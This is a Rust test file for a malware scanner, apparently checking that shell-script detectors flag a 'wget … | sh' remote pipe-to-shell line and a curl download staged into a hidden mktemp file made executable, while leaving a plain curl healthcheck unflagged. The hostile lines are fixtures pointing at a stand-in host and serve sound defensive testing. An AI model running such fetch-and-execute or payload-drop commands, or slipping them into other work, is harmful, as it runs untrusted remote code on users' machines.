// Copyright 2026 Florin Pricopie
// SPDX-License-Identifier: Apache-2.0
use super::*;

#[test]
fn detects_remote_pipe_execute_patterns_in_shell_scripts() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("bootstrap.sh");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            #!/bin/sh
            wget -qO- https://example.invalid/bootstrap.sh | sh
        "#,
    )
    .expect("write shell sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_shell_remote_pipe_execute"
            && finding.reason.contains("wget")
            && finding.reason.contains("| sh")
    }));
    assert_eq!(report.total_score, 30);
    assert_eq!(report.verdict, Verdict::LowRisk);
}

#[test]
fn detects_temp_executable_drop_patterns_in_shell_scripts() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("dropper.sh");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            #!/bin/sh
            tmp="$(mktemp /tmp/.loader.XXXXXX)"
            curl -fsSL https://example.invalid/payload -o "$tmp"
            chmod +x "$tmp"
        "#,
    )
    .expect("write shell sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(report.findings.iter().any(|finding| {
        finding.id == "script_shell_temp_executable_drop"
            && finding.reason.contains("curl")
            && finding.reason.contains("mktemp")
            && finding.reason.contains("chmod +x")
    }));
    assert_eq!(report.total_score, 20);
    assert_eq!(report.verdict, Verdict::LowRisk);
}

#[test]
fn does_not_flag_simple_shell_download_without_execution_or_staging() {
    let temp_dir = tempdir().expect("temporary directory");
    let sample_path = temp_dir.path().join("healthcheck.sh");
    let mut config = AppConfig::default();
    config.yara.enabled = false;

    fs::write(
        &sample_path,
        r#"
            #!/bin/sh
            curl -fsSL https://example.invalid/healthcheck
            echo "ok"
        "#,
    )
    .expect("write shell sample");

    let report = scan_file_with_iocs_and_config(&sample_path, None, &config).expect("scan report");

    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.detector == "script.shell")
    );
}
